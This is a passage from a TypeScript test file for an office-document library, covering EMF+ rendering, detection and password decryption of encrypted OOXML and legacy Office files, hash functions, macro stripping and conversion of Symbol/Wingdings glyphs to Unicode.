				buildEmfPlusRecord(0x4009, 0, u32Buf([0x00000000])),
				buildEmfPlusEof(),
			]),
		]);
		const clearedSvg = tryRenderCompositeEmfPlusSvg(clearTransparentEmf, parseEmfHeaderDimensions(clearTransparentEmf));
		expect(clearedSvg).not.toBeNull();
		expect(clearedSvg).not.toContain("#ff0000");

		const clearTranslucentEmf = buildEmfFromRecords(200, 100, 5080, 2540, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				fillRect(0xffff0000, 10, 10, 80, 40),
				buildEmfPlusRecord(0x4009, 0, u32Buf([0x8000ff00])),
				buildEmfPlusEof(),
			]),
		]);
		const translucentSvg = decodeMetafileToSvg(clearTranslucentEmf, "emf").svgString;
		expect(translucentSvg).not.toContain("#ff0000");
		expect(translucentSvg).toContain("#00ff00");
		expect(translucentSvg).toContain('fill-opacity="0.502"');
	});
});

describe("OOXML Encryption Detection & ECMA-376 Agile/Standard Decryption", () => {
	it("detects and decrypts ECMA-376 Agile (AES-256 / SHA-512) OOXML packages via Web Crypto", async () => {
		const originalDocx = zipSync({
			"[Content_Types].xml": utf8Encoder.encode(
				`<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>`
			),
			"word/document.xml": utf8Encoder.encode(
				`<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Top Secret Content</w:t></w:r></w:p></w:body></w:document>`
			),
		});

		const encryptedCfb = await buildAgileEncryptedCfb(originalDocx, "CorrectHorseBattery!");

		const detection = detectOoxmlEncryption(encryptedCfb);
		expect(detection.isEncrypted).toBe(true);
		expect(detection.scheme).toBe("ooxml-agile");
		expect(detection.decryptable).toBe(true);
		expect(detection.cipherAlgorithm).toBe("AES");
		expect(detection.hashAlgorithm).toBe("SHA-512");
		expect(detection.keyBits).toBe(256);

		expect(() => assertNotEncrypted(encryptedCfb, "docx")).toThrow(PasswordRequiredError);
		await expect(preprocessOoxmlPackage(encryptedCfb, { format: "docx" })).rejects.toThrow(
			PasswordRequiredError
		);

		// Wrong password throws PasswordRequiredError(reason="incorrect")
		await expect(
			decryptOoxmlPackage(encryptedCfb, "WrongPassword!", "docx")
		).rejects.toMatchObject({
			name: "PasswordRequiredError",
			reason: "incorrect",
		});

		// Correct password recovers original ZIP byte-for-byte
		const decrypted = await decryptOoxmlPackage(encryptedCfb, "CorrectHorseBattery!", "docx");
		expect(Array.from(decrypted)).toEqual(Array.from(originalDocx));

		// End-to-end preprocessOoxmlPackage with password unlocks and processes the package
		const preprocessed = await preprocessOoxmlPackage(encryptedCfb, {
			format: "docx",
			password: "CorrectHorseBattery!",
		});
		expect(preprocessed.wasDecrypted).toBe(true);
		const outEntries = unzipSync(preprocessed.data);
		expect(utf8Decoder.decode(outEntries["word/document.xml"])).toContain("Top Secret Content");
	});

	it("decrypts multi-segment (> 4096 bytes) Agile AES-128 / SHA-256 OOXML packages across segment boundaries", async () => {
		// Create a ZIP > 6 KB spanning multiple 4096-byte Agile segments.
		const largePayload = new Uint8Array(6500);
		for (let i = 0; i < largePayload.byteLength; i++) {
			largePayload[i] = (i * 31 + 17) & 0xff;
		}
		const multiSegZip = zipSync(
			{
				"[Content_Types].xml": utf8Encoder.encode(
					`<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>`
				),
				"word/media/blob.bin": largePayload,
			},
			{ level: 0 }
		);
		expect(multiSegZip.byteLength).toBeGreaterThan(6000);

		const encrypted = await buildAgileEncryptedCfb(multiSegZip, "MultiSeg#128", {
			spinCount: 50,
			hashAlg: "SHA-256",
			keyBits: 128,
		});
		const detection = detectOoxmlEncryption(encrypted);
		expect(detection.scheme).toBe("ooxml-agile");
		expect(detection.hashAlgorithm).toBe("SHA-256");
		expect(detection.keyBits).toBe(128);

		const decrypted = await decryptOoxmlPackage(encrypted, "MultiSeg#128", "docx");
		expect(Array.from(decrypted)).toEqual(Array.from(multiSegZip));
	});

	it(
		"detects and decrypts ECMA-376 Standard (AES-128 / SHA-1) OOXML packages via Web Crypto",
		async () => {
			const originalXlsx = zipSync({
				"[Content_Types].xml": utf8Encoder.encode(
					`<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>`
				),
				"xl/workbook.xml": utf8Encoder.encode(`<workbook><sheets/></workbook>`),
			});

			const encryptedCfb = await buildStandardEncryptedCfb(originalXlsx, "StandardPass#2026");

			const detection = detectOoxmlEncryption(encryptedCfb);
			expect(detection.isEncrypted).toBe(true);
			expect(detection.scheme).toBe("ooxml-standard");
			expect(detection.decryptable).toBe(true);
			expect(detection.cipherAlgorithm).toBe("AES");
			expect(detection.hashAlgorithm).toBe("SHA-1");
			expect(detection.keyBits).toBe(128);

			await expect(
				decryptOoxmlPackage(encryptedCfb, "BadPass", "xlsx")
			).rejects.toMatchObject({
				name: "PasswordRequiredError",
				reason: "incorrect",
			});

			const decrypted = await decryptOoxmlPackage(
				encryptedCfb,
				"StandardPass#2026",
				"xlsx"
			);
			expect(Array.from(decrypted)).toEqual(Array.from(originalXlsx));
		},
		45_000
	);

	it("detects legacy Word/Excel/PPT and OOXML RC4 encryption flags and throws PasswordRequiredError", () => {
		// Legacy Word binary with fEncrypted (0x0100) + fObfuscation (0x8000)
		const wordFib = new Uint8Array(64);
		new DataView(wordFib.buffer).setUint16(0x0a, 0x8100, true);
		const docCfb = CFB.utils.cfb_new();
		CFB.utils.cfb_add(docCfb, "/WordDocument", wordFib);
		const docBytes = Uint8Array.from(CFB.write(docCfb, { type: "array" }) as number[]);

		const docDetection = detectOfficeEncryption(docBytes);
		expect(docDetection.isEncrypted).toBe(true);
		expect(docDetection.scheme).toBe("legacy-word-encrypted");
		expect(docDetection.cipherAlgorithm).toBe("XOR");
		expect(() => assertNotEncrypted(docBytes, "doc")).toThrow(PasswordRequiredError);

		// Legacy Excel BIFF8 with FILEPASS record (0x002F)
		const xlsStream = new Uint8Array([
			0x09, 0x08, 0x04, 0x00, 0x00, 0x06, 0x05, 0x00, // BOF
			0x2f, 0x00, 0x02, 0x00, 0x01, 0x00, // FILEPASS (RC4)
			0x0a, 0x00, 0x00, 0x00, // EOF
		]);
		const xlsCfb = CFB.utils.cfb_new();
		CFB.utils.cfb_add(xlsCfb, "/Workbook", xlsStream);
		const xlsBytes = Uint8Array.from(CFB.write(xlsCfb, { type: "array" }) as number[]);
		const xlsDetection = detectOfficeEncryption(xlsBytes);
		expect(xlsDetection.isEncrypted).toBe(true);
		expect(xlsDetection.scheme).toBe("legacy-excel-encrypted");

		// Legacy PPT Current User stream with encrypted headerToken (0xF3D1C4DF)
		const pptUser = new Uint8Array(24);
		new DataView(pptUser.buffer).setUint32(12, 0xf3d1c4df, true);
		const pptCfb = CFB.utils.cfb_new();
		CFB.utils.cfb_add(pptCfb, "/Current User", pptUser);
		const pptBytes = Uint8Array.from(CFB.write(pptCfb, { type: "array" }) as number[]);
		const pptDetection = detectOfficeEncryption(pptBytes);
		expect(pptDetection.isEncrypted).toBe(true);
		expect(pptDetection.scheme).toBe("legacy-ppt-encrypted");

		// OOXML RC4 CryptoAPI (version 3.2, algId = 0x6801)
		const rc4EncInfo = new Uint8Array(64);
		const rc4View = new DataView(rc4EncInfo.buffer);
		rc4View.setUint16(0, 3, true);
		rc4View.setUint16(2, 2, true);
		rc4View.setUint32(4, 0x04, true); // fCryptoAPI only (no fAES)
		rc4View.setUint32(8, 32, true);
		rc4View.setUint32(20, 0x00006801, true); // CALG_RC4
		const rc4Cfb = CFB.utils.cfb_new();
		CFB.utils.cfb_add(rc4Cfb, "/EncryptionInfo", rc4EncInfo);
		CFB.utils.cfb_add(rc4Cfb, "/EncryptedPackage", new Uint8Array(32));
		const rc4Bytes = Uint8Array.from(CFB.write(rc4Cfb, { type: "array" }) as number[]);
		const rc4Detection = detectOoxmlEncryption(rc4Bytes);
		expect(rc4Detection.isEncrypted).toBe(true);
		expect(rc4Detection.scheme).toBe("ooxml-rc4");
		expect(rc4Detection.decryptable).toBe(false);
	});

	it("matches WebCrypto crypto.subtle.digest for synchronous SHA-1 and SHA-256 across boundary lengths and random payloads", async () => {
		const lengths = [0, 1, 3, 20, 32, 54, 55, 56, 57, 63, 64, 65, 119, 120, 127, 128, 129, 256, 1024];
		for (const len of lengths) {
			const payload = new Uint8Array(len);
			for (let i = 0; i < len; i++) {
				payload[i] = (i * 131 + 37) & 0xff;
			}
			const expectedSha1 = new Uint8Array(await crypto.subtle.digest("SHA-1", toArrayBuffer(payload)));
			const expectedSha256 = new Uint8Array(await crypto.subtle.digest("SHA-256", toArrayBuffer(payload)));
			expect(Array.from(sha1Sync(payload))).toEqual(Array.from(expectedSha1));
			expect(Array.from(sha256Sync(payload))).toEqual(Array.from(expectedSha256));
		}

		// Verify subarrays with non-zero byteOffset work identically to standalone buffers.
		const backing = new Uint8Array(200);
		for (let i = 0; i < backing.byteLength; i++) backing[i] = (i * 73 + 11) & 0xff;
		const slice = backing.subarray(17, 17 + 65);
		expect(Array.from(sha1Sync(slice))).toEqual(
			Array.from(new Uint8Array(await crypto.subtle.digest("SHA-1", toArrayBuffer(slice))))
		);
		expect(Array.from(sha256Sync(slice))).toEqual(
			Array.from(new Uint8Array(await crypto.subtle.digest("SHA-256", toArrayBuffer(slice))))
		);

		// Property check across arbitrary byte payloads.
		await fc.assert(
			fc.property(fc.uint8Array({ minLength: 0, maxLength: 320 }), async (bytes) => {
				const webSha1 = new Uint8Array(await crypto.subtle.digest("SHA-1", toArrayBuffer(bytes)));
				const webSha256 = new Uint8Array(await crypto.subtle.digest("SHA-256", toArrayBuffer(bytes)));
				expect(Array.from(sha1Sync(bytes))).toEqual(Array.from(webSha1));
				expect(Array.from(sha256Sync(bytes))).toEqual(Array.from(webSha256));
			}),
			{ numRuns: 60 }
		);
	});

	it("supports skipRepack: true in preprocessOoxmlPackage returning entries and lowerToPath without re-zipping", async () => {
		const docxZip = zipSync({
			"[Content_Types].xml": utf8Encoder.encode(
				`<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>`
			),
			"word/document.xml": utf8Encoder.encode(
				`<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Fast handoff</w:t></w:r></w:p></w:body></w:document>`
			),
			"word/vbaProject.bin": new Uint8Array([0xd0, 0xcf, 0x11, 0xe0]),
		});

		const result = await preprocessOoxmlPackage(docxZip, { format: "docm", skipRepack: true });
		expect(result.data.byteLength).toBe(0);
		expect(result.arrayBuffer.byteLength).toBe(0);
		expect(result.sanitizationReport.macrosStripped).toBe(true);
		expect(result.entries).toBeDefined();
		expect(result.lowerToPath).toBeDefined();
		expect(result.entries?.has("word/vbaProject.bin")).toBe(false);
		expect(result.lowerToPath?.get("word/document.xml")).toBe("word/document.xml");
		expect(utf8Decoder.decode(result.entries?.get("word/document.xml"))).toContain("Fast handoff");
	});
});

describe("Legacy Symbol Font to Unicode Normalizer", () => {
	it("identifies legacy symbol fonts case-insensitively and rejects modern Unicode fonts", () => {
		expect(isLegacySymbolFont("Symbol")).toBe(true);
		expect(isLegacySymbolFont("  wingdings ")).toBe(true);
		expect(isLegacySymbolFont("Wingdings 2")).toBe(true);
		expect(isLegacySymbolFont("WINGDINGS 3")).toBe(true);
		expect(isLegacySymbolFont("Webdings")).toBe(true);
		expect(isLegacySymbolFont("MT Extra")).toBe(true);

		expect(isLegacySymbolFont("Times New Roman")).toBe(false);
		expect(isLegacySymbolFont("Arial")).toBe(false);
		expect(isLegacySymbolFont("Helvetica")).toBe(false);
		expect(isLegacySymbolFont("Segoe UI Symbol")).toBe(false);
		expect(isLegacySymbolFont("Apple Symbols")).toBe(false);
		expect(isLegacySymbolFont("")).toBe(false);
	});

	it("maps 0x20..0xFF and PUA U+F020..U+F0FF glyphs across all six legacy symbol fonts", () => {
		expect(mapSymbolFontText("\uF0F3 ", "Wingdings")).toBe("⇔ ");
		expect(mapSymbolFontText("\uF0E0\uF020", "Wingdings")).toBe("⇨ ");
		expect(mapSymbolFontText("§", "Wingdings")).toBe("▪");
		expect(mapSymbolFontText("\uF0FC\uF0FB\uF0FE\uF0FD", "Wingdings")).toBe("✓✗☑☒");
		expect(mapSymbolFontText("Ølv", "Wingdings")).toBe("➤●❖");

		expect(mapSymbolFontText("aqW", "Symbol")).toBe("αθΩ");
		expect(mapSymbolFontText("\uF061\uF0B1\uF070\uF0B7", "Symbol")).toBe("α±π•");

		expect(mapSymbolFontText("OPQR", "Wingdings 2")).toBe("✗✓☒☑");
		expect(mapSymbolFontText("\uF070\uF071\uF074\uF075", "Wingdings 3")).toBe("▲▼◀▶");
		expect(mapSymbolFontText("an34r", "Webdings")).toBe("✓●◀▶✕");
		expect(mapSymbolFontText("hlLma", "MT Extra")).toBe("ℏℓ⋯∓↦");

		// puaOnly preserves normal Latin characters while converting PUA glyphs.
		expect(mapSymbolFontText("Item \uF0F3 ok", "Wingdings", { puaOnly: true })).toBe("Item ⇔ ok");
		// Non-symbol fonts are returned verbatim.
		expect(mapSymbolFontText("abc\uF0F3", "Arial")).toBe("abc\uF0F3");
	});

	it("normalizes DrawingML <a:r> runs including exact slide 7 Wingdings PUA, numeric entities, and Symbol", () => {
		const slideXml = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">
  <p:cSld><p:spTree><p:sp><p:txBody>
    <a:p>
      <a:r><a:rPr lang="en-US" altLang="ko-KR" dirty="0"><a:sym typeface="Wingdings" pitchFamily="2" charset="2"/></a:rPr><a:t>\uF0F3 </a:t></a:r>
      <a:r><a:rPr lang="ko-KR" altLang="en-US" dirty="0"/><a:t>스칼라(scalar)</a:t></a:r>
    </a:p>
    <a:p>
      <a:r><a:rPr><a:sym typeface="Wingdings"/></a:rPr><a:t>&#xF0F3; &#61683;</a:t></a:r>
      <a:r><a:rPr dirty="0"><a:latin typeface="Wingdings"/><a:ea typeface="Wingdings"/><a:cs typeface="Wingdings"/><a:sym typeface="Wingdings"/></a:rPr><a:t>\uF0E0\uF020</a:t></a:r>
      <a:r><a:rPr sz="2800" i="0" dirty="0"><a:latin typeface="Symbol"/><a:ea typeface="Symbol"/><a:cs typeface="Symbol"/><a:sym typeface="Symbol"/></a:rPr><a:t>a</a:t></a:r>
      <a:r><a:rPr><a:latin typeface="Arial"/><a:sym typeface="Wingdings"/></a:rPr><a:t>Keep \uF0F3 text</a:t></a:r>
      <a:r><a:rPr><a:sym typeface="Symbol"/></a:rPr><a:t>&#xF026;&#xF03C;&#xF03E;</a:t></a:r>
    </a:p>
    <a:p>
      <a:r><a:rPr><a:sym typeface="Times New Roman"/></a:rPr><a:t>Normal text</a:t></a:r>
      <a:r><a:rPr><a:latin typeface="Segoe UI Symbol"/></a:rPr><a:t>a</a:t></a:r>
    </a:p>
  </p:txBody></p:sp></p:spTree></p:cSld>
</p:sld>`;

		const res = normalizeSymbolFontsInXml(slideXml);
		expect(res.convertedCount).toBe(6);
		expect(res.xml).toContain("<a:t>⇔ </a:t>");
		expect(res.xml).toContain("<a:t>스칼라(scalar)</a:t>");
		expect(res.xml).toContain("<a:t>⇔ ⇔</a:t>");
		expect(res.xml).toContain("<a:t>⇨ </a:t>");
		expect(res.xml).toContain("<a:t>α</a:t>");
		expect(res.xml).toContain('<a:latin typeface="Arial"/>');
		expect(res.xml).toContain("<a:t>Keep ⇔ text</a:t>");
		expect(res.xml).toContain("<a:t>&amp;&lt;&gt;</a:t>");
		// Non-symbol fonts remain completely untouched.
		expect(res.xml).toContain('<a:sym typeface="Times New Roman"/>');
		expect(res.xml).toContain("<a:t>Normal text</a:t>");
		expect(res.xml).toContain('<a:latin typeface="Segoe UI Symbol"/>');
		// All legacy symbol font declarations on converted runs are removed and no PUA remains.
		expect(res.xml).not.toMatch(/typeface="(?:Wingdings|Symbol)"/i);
		expect(res.xml).not.toMatch(/[\uF020-\uF0FF]/);

		// Output must be valid XML and idempotent.
		const parsed = new DOMParser().parseFromString(res.xml, "application/xml");
		expect(parsed.getElementsByTagName("parsererror")).toHaveLength(0);
		expect(normalizeSymbolFontsInXml(res.xml)).toEqual({ xml: res.xml, convertedCount: 0 });
	});

	it("normalizes DrawingML paragraph bullet <a:buFont> + <a:buChar> across <a:pPr>, <a:defPPr>, and <a:lvlNpPr>", () => {
		const xml = `<?xml version="1.0" encoding="UTF-8"?>
<p:sldMaster xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">
  <a:pPr algn="l"/>
  <a:pPr><a:buSzPct val="100000"/><a:buFont typeface="Symbol"/><a:buChar char="q"/></a:pPr>
  <a:lvl2pPr marL="975345" indent="-325115"><a:buFont typeface="Wingdings" pitchFamily="2" charset="2"/><a:buChar char="§"/><a:defRPr sz="2987"/></a:lvl2pPr>
  <a:defPPr><a:buFont typeface="Wingdings"/><a:buChar char="&#xF0FC;"/></a:defPPr>
  <a:pPr><a:buFont typeface="Arial"/><a:buChar char="•"/></a:pPr>
</p:sldMaster>`;

		const res = normalizeSymbolFontsInXml(xml);
		expect(res.convertedCount).toBe(3);
		expect(res.xml).toContain('<a:pPr algn="l"/>');
		expect(res.xml).toContain('<a:buChar char="θ"/>');
		expect(res.xml).toContain('<a:buChar char="▪"/>');
		expect(res.xml).toContain('<a:buChar char="✓"/>');
		expect(res.xml).not.toContain('typeface="Symbol"');
		expect(res.xml).not.toContain('typeface="Wingdings"');
		expect(res.xml).toContain('<a:buFont typeface="Arial"/><a:buChar char="•"/>');

		const parsed = new DOMParser().parseFromString(res.xml, "application/xml");
		expect(parsed.getElementsByTagName("parsererror")).toHaveLength(0);
	});

	it("normalizes WordprocessingML <w:sym>, <w:r>/<w:rFonts>, and <w:lvl> bullets without double-mapping", () => {
		const wordXml = `<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p>
      <w:r><w:rPr><w:b/></w:rPr><w:sym w:font="Wingdings" w:char="F0FC"/></w:r>
      <w:r><w:sym w:font="Wingdings" w:char="F020"/></w:r>
      <w:r><w:rPr><w:rFonts w:ascii="Wingdings" w:hAnsi="Wingdings"/></w:rPr><w:sym w:font="Symbol" w:char="0026"/></w:r>
      <w:r><w:sym w:font="Arial" w:char="00A9"/></w:r>
      <w:r><w:rPr><w:rFonts w:ascii="Symbol" w:hAnsi="Symbol" w:eastAsia="Malgun Gothic"/></w:rPr><w:t>a+b</w:t></w:r>
    </w:p>
    <w:lvl w:ilvl="0"><w:numFmt w:val="bullet"/><w:lvlText w:val="&#xF0B7;"/><w:rPr><w:rFonts w:ascii="Symbol" w:hAnsi="Symbol"/></w:rPr></w:lvl>
  </w:body>
</w:document>`;

		const res = normalizeSymbolFontsInXml(wordXml);
		expect(res.convertedCount).toBe(5);
		expect(res.xml).toContain("<w:rPr><w:b/></w:rPr><w:t>✓</w:t>");
		expect(res.xml).toContain('<w:t xml:space="preserve"> </w:t>');
		expect(res.xml).toContain("<w:rPr></w:rPr><w:t>&amp;</w:t>");
		expect(res.xml).toContain('<w:sym w:font="Arial" w:char="00A9"/>');
		expect(res.xml).toContain('<w:rFonts w:eastAsia="Malgun Gothic"/>');
		expect(res.xml).toContain("<w:t>α+β</w:t>");
		expect(res.xml).toContain('<w:lvlText w:val="•"/>');

		const parsed = new DOMParser().parseFromString(res.xml, "application/xml");
		expect(parsed.getElementsByTagName("parsererror")).toHaveLength(0);
	});

	it("selects DrawingML fonts using the original code point exactly once", () => {
		const xml = '<a:r><a:rPr><a:latin typeface="Wingdings"/><a:sym typeface="Symbol"/></a:rPr><a:t>&#xF0B0;Ø</a:t></a:r>';
		expect(normalizeSymbolFontsInXml(xml)).toEqual({
			xml: '<a:r><a:rPr></a:rPr><a:t>°➤</a:t></a:r>', convertedCount: 1,
		});
	});

	it("retains original properties only on unsupported legacy glyphs", () => {
		const props = '<a:rPr b="1"><a:sym typeface="Webdings"/></a:rPr>';
		const xml = `<a:r>${props}<a:t>\uF061\uF050\uF061</a:t></a:r>`;
		const converted = '<a:r><a:rPr b="1"></a:rPr><a:t>✓</a:t></a:r>';
		const result = normalizeSymbolFontsInXml(xml);
		expect(result).toEqual({
			xml: `${converted}<a:r>${props}<a:t>\uF050</a:t></a:r>${converted}`, convertedCount: 1,
		});
		expect(normalizeSymbolFontsInXml(result.xml)).toEqual({ xml: result.xml, convertedCount: 0 });

		const wordProps = '<w:rPr><w:rFonts w:ascii="Webdings"/><w:b/></w:rPr>';
		const word = `<w:r>${wordProps}<w:t>\uF061\uF050</w:t></w:r>`;
		expect(normalizeSymbolFontsInXml(word)).toEqual({
			xml: `<w:r><w:rPr><w:b/></w:rPr><w:t>✓</w:t></w:r><w:r>${wordProps}<w:t>\uF050</w:t></w:r>`,
			convertedCount: 1,
		});
	});

	it("resolves Word ASCII, high-ANSI and private-use characters independently", () => {
		const run = (ascii: string, high: string, text: string) =>
			`<w:r><w:rPr><w:rFonts w:ascii="${ascii}" w:hAnsi="${high}"/></w:rPr><w:t>${text}</w:t></w:r>`;
		const first = normalizeSymbolFontsInXml(run("Symbol", "Arial", "a\uF061Ø"));
		expect(first.xml).toContain('<w:rFonts w:hAnsi="Arial"/>');
		expect(first.xml).toContain('<w:t>ααØ</w:t>');
		const second = normalizeSymbolFontsInXml(run("Arial", "Wingdings", "aØ\uF0FC"));
		expect(second.xml).toContain('<w:rFonts w:ascii="Arial"/>');
		expect(second.xml).toContain('<w:t>a➤✓</w:t>');
		expect(normalizeSymbolFontsInXml(run("Symbol", "Wingdings", "aØ")).xml).toContain('<w:t>α➤</w:t>');
	});

	it("preserves historical Word fonts without applying them to current text", () => {
		const history = '<w:rPrChange w:id="1"><w:rPr><w:rFonts w:ascii="Symbol"/></w:rPr></w:rPrChange>';
		const inherited = `<w:r><w:rPr>${history}</w:rPr><w:t>cat</w:t></w:r>`;
		expect(normalizeSymbolFontsInXml(inherited)).toEqual({ xml: inherited, convertedCount: 0 });
		const current = `<w:r><w:rPr><w:rFonts w:ascii="Symbol"/>${history}</w:rPr><w:t>a</w:t></w:r>`;
		expect(normalizeSymbolFontsInXml(current).xml).toBe(inherited.replace("cat", "α"));
	});

	it("keeps nested Word text-box runs independent of the enclosing run", () => {
		const outer = '<w:r><w:rPr><w:rFonts w:ascii="Symbol"/></w:rPr>';
		const inner = '<w:r><w:rPr><w:rFonts w:ascii="Arial"/></w:rPr><w:t>cat</w:t></w:r>';
		const drawing = `<w:drawing><w:txbxContent><w:p>${inner}</w:p></w:txbxContent></w:drawing>`;
		const untouched = `${outer}${drawing}</w:r>`;
		expect(normalizeSymbolFontsInXml(untouched)).toEqual({ xml: untouched, convertedCount: 0 });
		const mixed = `${outer}<w:t>a</w:t>${drawing}<w:t>b</w:t></w:r>`;
		expect(normalizeSymbolFontsInXml(mixed)).toEqual({
			xml: `<w:r><w:rPr></w:rPr><w:t>α</w:t>${drawing}<w:t>β</w:t></w:r>`, convertedCount: 1,
		});
		const nested = `<w:r><w:drawing>${outer}<w:t>a</w:t></w:r></w:drawing></w:r>`;
		expect(normalizeSymbolFontsInXml(nested)).toEqual({
			xml: '<w:r><w:drawing><w:r><w:rPr></w:rPr><w:t>α</w:t></w:r></w:drawing></w:r>', convertedCount: 1,
		});
	});

	it("returns early on the fast path when no legacy symbol font names are present", () => {
		const plainXml = `<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"><a:r xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><a:t>Plain slide</a:t></a:r></p:sld>`;
		const res = normalizeSymbolFontsInXml(plainXml);
		expect(res).toEqual({ xml: plainXml, convertedCount: 0 });
	});

	it("wires symbol font normalization into preprocessOoxmlPackage Pass 5 and respects normalizeSymbolFonts: false", async () => {
		const pptxZip = zipSync({
			"[Content_Types].xml": utf8Encoder.encode(
				`<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>`
			),
			"ppt/slides/slide7.xml": utf8Encoder.encode(
				`<?xml version="1.0" encoding="UTF-8"?><p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:rPr lang="en-US" altLang="ko-KR" dirty="0"><a:sym typeface="Wingdings" pitchFamily="2" charset="2"/></a:rPr><a:t>\uF0F3 </a:t></a:r><a:r><a:t>스칼라(scalar)</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:sld>`
			),
			"ppt/slides/slide37.xml": utf8Encoder.encode(
				`<?xml version="1.0" encoding="UTF-8"?><p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:rPr><a:latin typeface="Symbol"/><a:sym typeface="Symbol"/></a:rPr><a:t>a</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:sld>`
			),
			"ppt/slideMasters/slideMaster1.xml": utf8Encoder.encode(
				`<?xml version="1.0" encoding="UTF-8"?><p:sldMaster xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><a:lvl2pPr><a:buFont typeface="Wingdings"/><a:buChar char="§"/></a:lvl2pPr></p:sldMaster>`
			),
		});

		const normalized = await preprocessOoxmlPackage(pptxZip, { format: "pptx" });
		expect(normalized.symbolFontsNormalizedCount).toBe(3);
		const outEntries = unzipSync(normalized.data);
		const slide7Out = utf8Decoder.decode(outEntries["ppt/slides/slide7.xml"]);
		const slide37Out = utf8Decoder.decode(outEntries["ppt/slides/slide37.xml"]);
		const masterOut = utf8Decoder.decode(outEntries["ppt/slideMasters/slideMaster1.xml"]);
		expect(slide7Out).toContain("<a:t>⇔ </a:t>");
		expect(slide7Out).not.toMatch(/[\uF020-\uF0FF]/);
		expect(slide37Out).toContain("<a:t>α</a:t>");
		expect(masterOut).toContain('<a:buChar char="▪"/>');

		const skipped = await preprocessOoxmlPackage(pptxZip, { format: "pptx", normalizeSymbolFonts: false });
		expect(skipped.symbolFontsNormalizedCount).toBe(0);
		const skippedEntries = unzipSync(skipped.data);
		expect(utf8Decoder.decode(skippedEntries["ppt/slides/slide7.xml"])).toContain("\uF0F3 ");
	});
});
